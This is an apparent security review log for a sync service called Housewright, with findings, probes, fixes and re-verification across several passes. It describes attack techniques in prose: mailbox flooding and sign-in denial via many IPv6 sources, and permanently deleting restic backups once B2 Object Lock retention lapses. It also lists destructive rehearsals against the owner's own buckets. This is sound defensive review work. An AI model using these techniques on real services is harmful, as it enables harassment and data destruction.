| M1 | **Fixed** | Probe q1: the two review strings, `%2f`, a trailing dot, a punycode look-alike and `?@` are all refused. (`FCM.googleapis.com` is accepted because `url` lower-cases it, which is correct.) The endpoint is re-checked at send time, and the push agent follows no redirects. |
| M2 | **Fixed** | Probe q2: a block-only subscription from our own checkout is ignored, and a plan-price subscription with no checkout of ours is ignored, even when custom data names the household. The household is found by subscription id first, then by our checkout record, so a subscription cannot be moved by its custom data. `trialing` is not paid. |
| M3 | **Fixed, with a side effect** | Counters live in `accounts.db` and survive remove and re-add. See P3. |
| M4 | **Fixed, with a side effect** | Probe q6: the number is not in the e-mail. Killing a link needs its token, which only the mailbox has, so an outsider cannot kill a real person's link with wrong numbers. The page-attempt counter is read and then incremented without the lock, so parallel requests can make more than three guesses. Only the token holder can do that, so it is harmless. See P2. |
| M5 | **Fixed, with a side effect** | Probe q7: after 60 addresses × 5 junk starts, a customer still signs in. Junk `POST /v1/spaces` no longer spends a shared budget. See P2. |
| L1 | **Fixed, with a gap** | "Hosted" is sticky per server address, and the gate fails closed when the page cannot be fetched. It does not stick wrongly after a move: the key is the server URL, so the new self-hosted address is asked on its own. Gap: see P4. |
| L2 | **Fixed** | `tick` prunes sent reminders (7 days), usage (13 months) and counters (2 days). |
| L3 | **Fixed, with a regression** | A stale cancel now asks Paddle. A second subscription is cancelled, and the one cancelled is always the *event's* new subscription, never the one the household holds. But see P1. |
| L4 | **Fixed** | Allowance is reserved before the provider call and refunded on failure. A crash between reserve and refund loses one unit, so the household is under-served, never overcharged; the counter resets monthly or daily. A call that crosses midnight or a month boundary refunds the next period's counter (off by one, harmless). |
| L5 | **Fixed on paper, unverified** | The unit no longer prunes, and the key is documented without `deleteFiles`. See P5. |
| L6 | **Fixed** | The drafts now match the code on retention, provider logs, paid-only extras and backup age. |
| N1, N2, N3, N4, N7 | **Fixed** | Tests or the unit file. N2: 61 days enforced. N4: a failed import purges what it wrote. |
| N5 | **Fixed, with a caveat** | The release number is signed and monotonic, but see P6. |
| N6, N8, N9 | **Documented** | — |

### New findings

**P1 (Medium, regression). A household deleted after its 60 days can never pay again; the payment is taken and the subscription cancelled.**

Where: `accounts.rs:842-853`. The "duplicate or orphaned" arm fires when `p.state == "deleted"`.

What goes wrong:

1. A lapsed household is purged after 60 days. Its row stays, with state `deleted` (D-209: "the account may start again with a plan").
2. `checkout` still allows a new month or year plan for it.
3. The new subscription arrives with our own checkout's transaction id.
4. The webhook treats it as orphaned and cancels it "now".
5. The person has paid, gets nothing, and the plan stays `deleted`.

Confirmed by probe q3. Ninety-five days of ticks took the household to `deleted`. A paid checkout was then followed by `cancels=[("sub_return","now")]`, and the state stayed `deleted`.

Fix: treat `deleted` like `read_only` here, so the plan is applied and the household can claim a new space. Keep the cancel only for a row that no longer exists (an account deleted mid-checkout). Add the probe as a test.

**P2 (Medium). Three waiting links per mailbox let a few addresses keep a person from starting a sign-in, and send them more mail than before.**

Where: `accounts.rs:104-117`, with `MAILBOX_WAITING = 3`.

What goes wrong:

- The cap counts *anyone's* pending links. An attacker re-fills the three slots as each 15-minute link expires.
- Probe q4: six attacker addresses polling once a minute for 2 hours sent the victim 21 e-mails, and the victim managed 3 of 24 sign-in starts. With a tighter loop the victim gets almost none.
- That is up to 12 e-mails an hour per mailbox; it was 3 before the fix.
- "This was not me" frees a slot, but the attacker re-fills it at once.
- Sessions already signed in are unaffected.

Fix:

- Let a new start *replace* the oldest pending link for that mailbox instead of refusing (only the newest three stay alive).
- Cap e-mails per mailbox per hour separately (for example 4), and when the cap is hit, create the sign-in without mailing.
- Or count waiting links per (mailbox, client /64), so one source cannot fill another's slots.

**P3 (Low). The per-recipient code limit lets anyone block an address or number from being added, for a day.**

Where: `extras.rs` (the `rcpt:` counter), with `codes_per_recipient_day = 3`.

What goes wrong:

- Probe q5: Eve's trial household added and removed `ana@example.org` three times. Ana's own household then got `429` adding her own address.
- Any trial account can do this to 10 addresses a day; a phone number needs a paid household.
- The service-wide `daily_code_mail` (2,000) can also be used up by about 200 throwaway trials, which stops every e-mail-reminder setup for the day.
- The `rcpt` and `adds` counters are also not given back when the code fails to send or the service ceiling refuses it.

Fix:

- Count per (recipient, household): 3 a day each, with a higher absolute per-recipient cap such as 10.
- Refund the counters on send failure.
- Raise `daily_code_mail`, or count it per account age.

**P4 (Low). The build-time hosting address that makes "hosted" sticky (L1) is a Rust compile-time variable that GO-LIVE never sets.**

Where: `crates/api/src/hosting.rs:61` reads `option_env!("HW_HOSTING_URL")`. GO-LIVE (line 37) and the app use only `VITE_HOSTING_URL`.

What goes wrong: a production build therefore compares against the placeholder `https://hosting.housewright.example`. Stickiness then rests only on the first `/v1/health` answer. That is still fail-closed for a server that ever said "hosted", so the effect is limited to a server that lies on first contact.

Status: confirmed by grep.

Fix: derive both from one setting (pass `VITE_HOSTING_URL` through as `HW_HOSTING_URL` in the build scripts), and list it in GO-LIVE.

**P5 (Low, needs a test before go-live). restic with a no-delete B2 key.**

What goes wrong: restic removes its own lock files after every backup. With a key that lacks `deleteFiles` (or with Object Lock), I expect lock removal to fail. Each backup may then end with a warning or a non-zero exit, and stale locks will pile up until the owner's machine runs `restic unlock`. I could not check this here because no external services were allowed.

Fix:

- Run one backup against a real bucket with the restricted key before go-live.
- Make the unit's success check tolerate the lock-removal warning, or use restic's `--no-lock` for `backup` only if the owner's prune runs `unlock` first.
- Alternatively use `rest-server --append-only`.

**P6 (Low). The page-release minimum is global per device and has no reset.**

Where: `crates/api/src/hosting.rs:450-460` (`PAGE_MIN`); `page.rs` also applies the minimum to the app's own page.

What goes wrong:

- If the owner ever restarts release numbering (a lost key, a fork, a mistake), every device that saw a higher number refuses all hosted links (`page_mismatch`), even its own built-in page.
- The only way out is clearing the app's data.
- A tester who points the app at a staging server with a newer signed release raises the minimum for production too.
- This does not brick the app: only new hosted links stop, existing links keep working, and the warning says so.

Fix:

- Keep the minimum per server URL.
- Document that release numbers must never go down (and that a new key does not reset them).
- Consider letting a signed "epoch" bump reset the counter.

### Verdict (pass 2)

**Ship after fixes.**

H1, H2, M1 and M2 are properly fixed, and so are most of the rest. Two things should be fixed before real customers:

- **P1:** a lapsed-then-deleted household cannot pay again, and is charged and cancelled when it tries.
- **P2:** the sign-in mailbox cap can be used to keep a person from signing in.

P3–P6 are small, and P5 needs one real backup run before go-live.

## Fixes (pass 2)

All recorded as D-229 in `docs/DECISIONS.md`. Tests named without a path are in `crates/sync/tests/hosted.rs`.

### P1. A deleted household that pays again

**Fix.**

- The webhook's "duplicate" rule now applies only to a household that is already paid (`active`/`past_due` with a subscription).
- A `deleted` household's payment is applied like a return from read-only. The household becomes `active`, then claims a fresh, empty space.
- A cancel remains only for a checkout whose account no longer exists.

**Test.** `a_deleted_household_can_pay_again_and_start_fresh`. This is the probe-q3 path: 95 days of ticks to `deleted`, then pay. The test checks that no cancel happened, the state is `active`, and a new space is set up and syncs.

### P2. The mailbox cap

**Fix.** Waiting links and e-mails are now counted per mailbox **and source**, where a source is an IPv4 address or an IPv6 /64, stored as `signins.source`.

- Each source keeps at most three waiting links.
- A new start replaces that source's oldest link instead of being refused.
- A source can cause at most 4 e-mails an hour to a mailbox. Past that, the sign-in is created without a mail, and the answer is the same.

Another source's traffic therefore never touches a person's link or their slots.

**Tests.**

- `attackers_cannot_keep_a_person_from_getting_a_working_link`: six attacker addresses run for two hours and keep going. The victim's link works, and the mail count is bounded.
- `magic_links_are_single_use_expire_and_do_not_enumerate`: per-source replacement and the hourly mail cap.

### P3. Code limits

**Fix.**

- Codes are counted per (address, household), 3 a day.
- The per-address ceiling is higher, `codes_per_address_day = 10`.
- Trials get a smaller share of code e-mails, `daily_code_mail_trial = 500`, out of the default `daily_code_mail` (raised to 5,000).
- Every counter taken is given back when a later check refuses, or when the code fails to send.

**Test.** `code_limits_are_per_household_and_trials_have_their_own_share`. It checks four things:

- Eve's trial cannot lock Ana's household out of Ana's address.
- The trial share runs out with `busy`.
- A refusal leaves the counters unchanged.
- A paid household is unaffected.

### P4. One hosting-address setting

**Fix.**

- `crates/api/build.rs` reads `HW_HOSTING_URL` or `VITE_HOSTING_URL` and panics when the two differ. The result feeds `env!("HOUSEWRIGHT_HOSTING_URL")`.
- `app/vite.config.ts` uses the same rule (`app/src/lib/hosting-url.ts`), and the web interface reads `__HOSTING_URL__`.
- GO-LIVE step 3 names the one setting and the build commands that need it.

**Tests.**

- `app/src/lib/hosting-url.test.ts`.
- A manual check, `HW_HOSTING_URL=https://a.example VITE_HOSTING_URL=https://b.example cargo check -p housewright-api`, stops with "differ".

### P5. restic with a no-delete key

**Finding confirmed by documentation:**

- restic removes its own lock file after every `backup`.
- The global `--no-lock` is not honoured by `backup`.

So a key without `deleteFiles` does not work.

**Chosen approach.**

- The server's key has `deleteFiles`, but not `bypassGovernance` or `writeFileRetentions`.
- The bucket has Object Lock with a 6-day compliance-mode default retention.
- An S3 delete only hides the newest version, so nothing can be destroyed from the server inside the lock.
- Prune runs from the owner's machine as `unlock`, then `forget … --prune --max-unused unlimited`. That deletes only fully unused packs, which are at least 7 days old.

GO-LIVE says "Verify with one real backup run before go-live". The check is no lock error and no stale lock, and that the locked versions are still in the B2 console after a test `forget --prune`. If either check fails, it falls back to `rest-server --append-only`.

**Test.** None in code: the unit and env comments are updated. Not run here, because external services are not allowed.

### P6. The page-release minimum

**Fix.**

- The minimum is kept per server address (`hosting:page_min_release:<server>`).
- `PageCheck.rolled_back` marks a genuine release that is older than one already accepted from that server.
- The hosting card shows a calm notice ("links you already gave out keep working") and a "Trust this server's page again" button. The button asks for confirmation, then clears only that server's minimum (`hosting_page_trust_again`) and checks again.
- Only new hosted links on that server pause; nothing else on the device is affected.
- GO-LIVE and D-229 say release numbers must never go down, and that a new key does not reset them.

**Tests.**

- `crates/crypto/src/page.rs`: `rolled_back` is set for an older genuine page, and not for a changed one.
- `app/src/screens/Extras.test.ts`, "Tenant page rollback": the notice, the confirmation and the call.

---

## Verification (pass 3)

I checked HEAD `9c056ec` against the "Fixes (pass 2)" section on 2026-11-29. Nothing in the worktree was changed except this section.

**What I ran:**

- `cargo test -p housewright-sync --test hosted`: 25 tests, all pass.
- `cargo test -p housewright-crypto --lib page`: 5 tests, all pass.
- Probes q3, q5 and a new q4b, in `p11/probe/tests/probe3.rs`. The build folder is removed.

### Status of each item

| Item | Status | Evidence |
|---|---|---|
| P1 | **Fixed** | Probe q3: after 95 days the household is `deleted`. A paid checkout then makes it `active`, with no cancel. The payment cannot be tied to the wrong space. The checkout record names the household's own reference, deletion cleared its `space`, and a new space is bound only through a fresh claim issued to that account's session. A deleted *account* has no row left, so its payment is still cancelled. |
| P2 | **Fixed for lockout; new flood (Q1)** | A source's starts can no longer cancel or crowd out another source's links. In q4b the victim's own start was answered and mailed during a flood. But there is now no total cap on mail to one mailbox. |
| P3 | **Fixed, small remainder (Q3)** | Probe q5: after Eve used her trial's three codes on Ana's address, Ana can still add it. Counters are given back on refusal and on send failure. |
| P4 | **Fixed** | `crates/api/build.rs` reads `HW_HOSTING_URL` or `VITE_HOSTING_URL`, stops the build if they differ, and feeds `env!("HOUSEWRIGHT_HOSTING_URL")`. GO-LIVE names the setting. |
| P5 | **Not fixed: the design does not do what it claims (Q2)** | See Q2. |
| P6 | **Fixed, small remainder (Q4)** | The minimum is kept per server, with the same normalisation on read, write and reset. The reset is offered only when the served page is a *genuine* release (the app's own page, or one signed by a trusted key) older than one already seen. |

### New findings

**Q1 (Medium). Mail to one mailbox is now bounded only by how many sources an attacker has.**

Where: `accounts.rs:124-135`. The limit is `MAILS_PER_SOURCE_HOUR = 4` per (mailbox, source). There is no per-mailbox total and no service-wide sign-in ceiling; the global ceiling was removed in pass 1 (M5).

What goes wrong:

- One IPv6 /64 is one source. A /48 holds 65,536 of them, and the per-address limiter allows 30 starts an hour from each.
- So one /48 can send about 260,000 sign-in e-mails an hour to one victim.
- It also burns the Postmark sender reputation that every customer's sign-in depends on.

Probe q4b sent 2,000 /64s from one /48, 5 starts each, over about 50 simulated minutes. All 10,000 starts were accepted, and 8,000 e-mails went to `victim@example.org`.

The victim's own sign-in still worked. That is the point of P2's design, but it now costs the victim's inbox.

Fix: keep per-source slots, which prevent lockout, and add mail ceilings:

- Group IPv6 sources at /48 (not /64) for the mailbox mail counter, and IPv4 at /24.
- Add a total per mailbox, for example 10 e-mails an hour and 30 a day. Past it, make links without mail.
- Restore a service-wide sign-in mail ceiling with an operator alert.

This trades a little lockout risk back in. During such a flood a person may not get a fresh e-mail until the hour turns. Their existing 90-day sessions keep working, and cancelling is also possible in Paddle's portal or by writing to support. Say so in SECURITY.md.

**Q2 (Medium). Object Lock with a 6-day default retention does not stop a compromised server from destroying the backups.**

Where:

- `docs/GO-LIVE.md` §9
- `deploy/hosted/backup.env.example`
- `deploy/hosted/housewright-backup.service`
- D-227

What is wrong:

- B2's default retention locks each file *version* for 6 days from its upload, and never extends it. Only a key with `writeFileRetentions` can extend it, and the design deliberately withholds that.
- restic never rewrites a file it has stored. The repository `config` and `keys/` are written once, when the repository is created. Pack files are deduplicated: a snapshot taken today still points at packs uploaded at the first backup.
- After day 6, every one of those older versions is unlocked.
- The server's key has `deleteFiles`. With it, the B2 native API (`b2_delete_file_version`) or an S3 `DeleteObject` with a `versionId` permanently removes any unlocked version. That is a real delete, not a hide.
- So someone who takes over the server can delete `config`, `keys/` and every pack older than 6 days. That leaves *every* snapshot, including the ones still locked, unreadable: the locked recent packs depend on the deleted old ones, and without `keys/` the repository cannot be opened at all.
- "Nothing can be destroyed from the server inside the lock" is true only for the newest 6 days of uploads, and those are useless alone.
- On compliance versus governance: in compliance mode, `bypassGovernance` makes no difference; nobody can delete a version *during* its retention. The flaw is what happens *after* the retention ends, not during it.
- The GO-LIVE "verify" step runs `forget --prune` on a fresh snapshot. All its files are still inside their 6 days, so the check will pass and give false assurance.
- On restic itself, the docs' starting point is right. `backup` takes a non-exclusive lock and deletes it at the end, so a key without delete rights leaves stale locks. I did not check this against a real bucket.

Status: confirmed by reasoning from how B2 retention and restic's storage layout work. No real bucket was used.

Fix (pick one):

1. **`rest-server --append-only`** on a machine the server cannot log into. It refuses deletes except for lock files, which is exactly restic's need. This is the documented fallback; make it the primary design.
2. **A second, owner-controlled copy.** B2 bucket replication, or an owner-run `restic copy`, into a bucket whose keys never touch the server.
3. **Keep Object Lock, but extend retention regularly from the owner's machine** (`writeFileRetentions` on the owner's key only). Extend every object still referenced by a kept snapshot (all packs plus `config` and `keys/`) beyond the next extension run. This is fiddly and easy to get wrong.

Whichever you pick, change the GO-LIVE check. Try deleting a version *older than the retention period* using the server's key, and confirm the repository still opens.

**Q3 (Low). One address can still be locked out for everyone by four households.**

Where: `extras.rs`.

What goes wrong: `rcptall:` allows 10 codes a day to one address, and each household may send 3. Four throwaway trial households (12 codes) use up a stranger's or a customer's daily total. The victim then cannot add their own address until the next UTC day. The trial share (`daily_code_mail_trial = 500`) caps how widely this can be done, at about 160 addresses a day.

Fix: exempt the address of the household's own account e-mail from `rcptall`, or count `rcptall` only for households older than a day. Alternatively, accept and document it.

**Q4 (Low). "Trust this server's page again" is offered for any genuine older release, with a generic confirmation.**

Where: `Hosting.svelte:186-205`, `hosting_page_trust_again`.

What goes wrong:

- The party that benefits from a rollback is the operator, the very party the check is meant to watch.
- Only genuine releases can be re-trusted: the app's own page, or one signed by a trusted key. A modified page stays refused. So the worst case is rolling back to an old, signed page with a known flaw.
- The confirmation does not say which release the server serves, which one was seen before, or that support will never ask for this.

A support e-mail saying "please click Trust again after our restore" would work on most people.

Fix:

- Show both release numbers in the confirmation, and add "Housewright support will never ask you to do this".
- Refuse a reset to a release older than the app's own `PAGE_RELEASE`. A restore should never need it.
- Optionally, require the reset on each device separately, which it already is, and record it in the activity log.

Also noted: `confirm()` in the Tauri Android webview needs the webview's JavaScript dialog support. Other screens already use it, so this is not new, but it is untested here.

### Verdict (pass 3)

**Ship after fixes.**

Fixed: P1, P3 and P4. P6 is fixed apart from Q4. P2 is fixed for lockout but has a new mail flood (Q1).

Before go-live:

- **Q1:** add mailbox and wider-prefix mail ceilings.
- **Q2:** the backup design must change. Use append-only rest-server, or an owner-controlled copy. The current Object Lock setup gives a compromised server a way to destroy every backup after 6 days.

Q3 and Q4 are small.

## Fixes (pass 3)

The decisions are D-230 and D-231 in `docs/DECISIONS.md`. Tests named without a path are in `crates/sync/tests/hosted.rs`.

### Q1. Sign-in mail ceilings

**Fix.** Sign-in e-mails now have four caps:

- **Per network and mailbox:** each network may send at most 4 e-mails an hour to one mailbox. A network is an IPv6 /48 or an IPv4 /24 (`limit::network_key`).
- **Per mailbox, from everyone together:** 10 an hour and 30 a UTC day.
- **Service-wide:** `daily_signin_mail`, 50,000 a day. Reaching it logs one `ALERT` line a day.

Past any cap, the link is still made without mail, and the answer looks the same. The app says to use an earlier e-mail's link or code, or to try again in an hour.

Link slots stay per source (an IPv4 address or an IPv6 /64), so nobody can cancel anyone else's link. SECURITY.md describes the remaining trade-off: during a flood a person waits for the hour to turn, while their sessions keep working and cancelling stays possible through Paddle's portal or support.

**Test.** `a_network_of_sources_cannot_flood_a_mailbox`, the reviewer's q4b scenario: 2,000 /64s in one /48, 5 starts each.

- Every start gets the same answer.
- The person's link from before the flood still works during it.
- The mailbox gets at most 10 e-mails in the hour and at most 30 in a day.
- After the hour turns, the person gets a fresh link and signs in.

`limit::tests::network_keys` covers the network keys.

### Q2. Backups out of the server's reach

**Fix.** Replaced by D-230. The server keeps a normal working repository in Backblaze account 1, and prunes it itself. **B2 cross-account replication** copies every file into a bucket in a separate account 2 that only the owner can sign in to.

- Account 2 has Object Lock (30 days, compliance) and keeps all versions.
- No account-2 key ever goes on the server.

This was chosen as the simplest for a non-programmer owner: it is set up once in the web console, and nothing has to keep running. GO-LIVE documents two alternatives: a weekly `restic copy` from the owner's computer, or `rest-server --append-only` on a second machine.

GO-LIVE step 9 now has the real check, marked as required before go-live:

1. Using the server's key, permanently delete `config`, `keys/`, and a pack version older than the 30-day retention.
2. Confirm the working repository no longer opens.
3. Restore from account 2 using only account 2's key.
4. Note whether hide markers were replicated.

The backup unit and `backup.env.example` are updated, and the privacy draft now mentions the second copy.

**Test.** None in code: this is a deployment design, and no external services were allowed.

### Q3. The account's own address

**Fix.** The paying account's own sign-in address is exempt from the per-address total (`rcptall`), so other households cannot use it up for its owner. A stranger's address can still be held for a day by several households. That is bounded by the trial share, and is accepted and documented (D-231).

**Test.** `the_accounts_own_address_cannot_be_used_up_by_others`.

### Q4. "Trust again"

**Fix.**

- `PageCheck` now carries `served_release` and `seen_release`.
- The notice and the confirmation show both numbers, and say "Housewright support will never ask you to do this".
- `hosting_page_trust_again` sets this server's minimum only down to the release being served.
- It refuses when the page is not rolled back, and it refuses anything below the app's own `PAGE_RELEASE` (`trust_again_min`).
- It still needs doing per device. It is not recorded in the activity log.

**Tests.**

- `crates/api/src/hosting.rs`: `trusting_a_page_again_never_goes_below_the_apps_own_release`.
- `app/src/screens/Extras.test.ts`, "Tenant page rollback": the numbers and the warning in the confirmation.

---

## Verification (pass 4)

I checked HEAD `be17d04` against the "Fixes (pass 3)" section on 2026-11-29. Nothing in the worktree was changed except this section.

**Probes.** These are in `p11/probe/tests/probe4.rs`. The build folder is removed.

- **q4b, re-run:** 2,000 /64s from one /48, 5 starts each. All 10,000 starts were answered, and the victim got **4** e-mails (it was 8,000 in pass 3).
- **r1, new:** a lockout test.
  - Right after midnight UTC, the attacker spends the victim's hourly cap of 10.
  - For each of the next three hours, 3 /24s × 4 starts get in before the victim's own try.
  - The victim then tries once an hour for 19 hours, and gets **0** e-mails.

### Status of each item

| Item | Status |
|---|---|
| Q1 | **Fixed as a flood.** The per-/48 and per-/24 counter, the per-mailbox hourly and daily totals, and the service ceiling with its alert are all in `accounts.rs`, and every counter taken is given back on refusal. **The trade-off is real, though; see R1.** |
| Q2 | **Fixed in design; the verification step is incomplete.** See R2 and R3. |
| Q3 | **Fixed.** The account's own e-mail address is exempt from `rcptall` for that account's own household. Strangers' addresses still have the accepted, documented day-long limit (D-231). |
| Q4 | **Fixed.** The confirmation shows both release numbers and the "support will never ask" warning. `trust_again_min` refuses anything that is not rolled back, refuses anything below the app's own `PAGE_RELEASE`, and lowers the minimum only to the release being served. Its unit test covers each case. |

### New findings

**R1 (Low, accepted trade-off; better design suggested). The per-mailbox totals let anyone deny a person sign-in mail, for a whole UTC day, every day.**

Where: `accounts.rs`, the `mailh:` and `maild:` keys (10 an hour, 30 a day).

What goes wrong:

- Probe r1 shows that about 42 starts spread over four hours from three or more networks are enough. The victim then gets no sign-in e-mail until midnight UTC.
- Repeating that daily denies mail indefinitely.
- What still works: existing 90-day sessions, Paddle's own portal (Paddle sends its own e-mail), and devices syncing.
- What is lost: signing in on a new device, account deletion and the server-copy download from a device without a session, and first-time sign-up for that address.

Is the trade-off acceptable? For launch, yes. It is documented, it denies no data and costs no money, and the alternative is the Q1 flood. But it is a standing harassment tool, so I suggest the following.

**Better design.** This keeps M5 and Q1 closed.

- When a sign-in finishes, also give the device a long-lived "returning device" key: 32 random bytes, stored hashed in `accounts.db` against the account, valid for a year, revoked on sign-out-everywhere or account deletion.
- A start that presents a valid key for that mailbox gets its own small budget: 3 e-mails an hour and 6 a day *per key*. That budget is outside the shared `mailh` and `maild` totals.
- The rest stays as now, with per-network and service caps still applying.
- An attacker cannot get a key without a completed sign-in to that mailbox, so they cannot reach this budget (M5 stays closed). The budget is bounded per key, and keys exist only for real devices, so it cannot be used to flood (Q1 stays closed).
- A person who has lost every device falls back to support, as now.

**R2 (Medium, deployment). The GO-LIVE step 9 check proves that deletions do not propagate. It does not prove that account 2 can restore after an attacker *overwrites* or *hides* files.**

The coordinator asked four questions about B2 cross-account replication. My reasoning is from how B2 is documented to behave, with no real account used. Each answer below should be confirmed in the real run.

1. **Are deletions or hide markers copied?**
   - Deleting a specific file version in the source is not replicated.
   - Hide markers (what an S3 `DeleteObject` without a version id makes) *are* replicated. In account 2 the file then shows as hidden, and restic's S3 listing will not see it.
   - Unhiding means deleting the hide marker in account 2. A hide marker has no retention of its own, so the owner's key should be able to delete it even in a compliance-locked bucket.
   - Step 5 says to unhide, but does not make "restore after hiding everything" a required pass.
2. **Can the source account's key affect the destination?**
   - Not directly. The replication rule uses an account 2 key that Backblaze holds, and the server's key belongs to account 1.
   - But the server *can* write: every file it uploads to account 1 is replicated. An attacker can upload new versions of `config`, `keys/*`, `index/*` and packs full of garbage.
   - In account 2 those become the *current* versions, locked for 30 days in compliance mode. The owner cannot delete them, and restic reads the current version. So the copy is "unopenable" for 30 days unless the owner restores *from older versions*.
   - The good versions are still there (all versions are kept), so nothing is destroyed, but the documented restore (`restic -r s3:… restore latest`) does not work.
   - **Fix:** document and rehearse a point-in-time restore. For example, `rclone copy --b2-versions-at <time before the break-in> b2copy:{{B2_COPY_BUCKET}} /restore-repo`, then run restic on that local copy. Add "attacker overwrites `config` and `keys/` with garbage" as step 3b of the check.
   - Separately, the server's key must lack `writeBuckets`, `writeBucketReplications`, `writeBucketRetentions`, `writeBucketEncryption` and `writeFileRetentions`. Otherwise the server could switch replication off, silently, for all future backups. GO-LIVE says only "normal read, write and delete rights", so list the exact capabilities (`listBuckets`, `listFiles`, `readFiles`, `writeFiles`, `deleteFiles`).
3. **Does Object Lock on the destination hold for replicated files?**
   - A replicated file is a new upload into account 2, and should get account 2's default retention (30 days, compliance) when the source file has none.
   - This is exactly the kind of thing to confirm, not assume.
   - **Fix:** in step 5, open a replicated pack's file info in account 2 and confirm it shows retention "compliance, until <upload + 30 days>".
4. **Does the step 9 check prove the property?**
   - Partly. It proves deletion of versions does not reach account 2, and that a normal restore from account 2 works.
   - It does not prove:
     - (a) restore after overwrite (above);
     - (b) restore after hide markers;
     - (c) that replicated files are really locked;
     - (d) that the server's key cannot change the replication rule;
     - (e) that the owner would *notice* replication stopping.
   - **Fix:** for (e), add a check that alerts when account 2's newest file is more than 2 days old. The uptime monitor in GO-LIVE §13 could do it with an account 2 read-only key, kept off the server.

**R3 (Low). The privacy draft's "at most about 13 months" depends on the owner remembering to rotate account 2 every year.**

Account 2 is never pruned, so a deleted household's ciphertext and the account's e-mail address in `accounts.db` snapshots stay there until the yearly rotation. That matches the draft only if the rotation happens.

Fix: add the rotation to the GO-LIVE recurring-tasks list, with a calendar reminder. Or set the copy bucket's lifecycle to delete versions about 13 months after they are hidden, which keeps Object Lock's 30 days and bounds retention automatically.

### Verdict (pass 4)

**Ship, once the go-live backup check is extended (R2).**

All code findings from passes 1–3 are fixed:

- H1, H2, M1–M5, L1–L6
- the notes
- P1–P6
- Q1, Q3, Q4

Each fix was checked in code, and the probed ones by probes.

What remains:

- **R2:** a deployment check to extend before go-live. Add overwrite and hide restores, confirm retention on replicated files, list the server key's capabilities exactly, and add a replication freshness alert.
- **R1:** a documented trade-off, with a better design suggested for later.
- **R3:** an operational reminder.

None of these blocks merging the branch. R2 blocks taking real customers.

## Fixes (pass 4, documentation)

**R1.** Recorded in SECURITY.md as an accepted trade-off. The record covers what still works, what waits, and that support can help. The returning-device key is proposed as owner question **Q-55**.

**R2.** GO-LIVE step 9 has been rewritten (D-232).

The server's key now has exactly `listBuckets`, `listFiles`, `readFiles`, `writeFiles` and `deleteFiles`. The section lists the rights the key must not have: the bucket, replication, lifecycle, retention, legal-hold and key-management capabilities.

Six rehearsals are now required before go-live:

1. A normal backup.
2. Object Lock retention shows on a replicated pack.
3. A deletion attack, including versions older than the retention window.
4. An overwrite attack with garbage `config`, `keys/` and packs, followed by a point-in-time restore from account 2 using `rclone copy --b2-version-at` and then restic on the local copy.
5. A hide attack followed by an unhide, by deleting the hide markers or with a point-in-time copy.
6. The server key's limits: it cannot change replication, lifecycle or Object Lock.

The rclone flag must be checked against the installed version.

There is also a staleness alert: a B2 event notification on account 2 calls a dead-man's-switch service (Healthchecks.io's free tier), which e-mails the owner after 2 days without a new file. It needs no code of ours and is rehearsed once. If event notifications are not available, the fallback is a monthly calendar reminder.

**R3.**

- Account 1 deletes hidden versions after 1 day.
- Account 2's lifecycle deletes versions 270 days after they are hidden, and never deletes current versions, so it stays compatible with the 30-day Object Lock.
- Pruning hides packs in account 1, and the hides are replicated, so account 2 follows about 9 months behind. A deleted household is gone from every copy within about 13 months. The privacy draft now says exactly that.

If rehearsal 5 shows that hides are not replicated, a yearly bucket replacement is listed under "Recurring tasks" instead.

**Also.** GO-LIVE now has a "Recurring tasks" list: monthly checks, a quarterly restore drill from account 2, and the conditional yearly task.
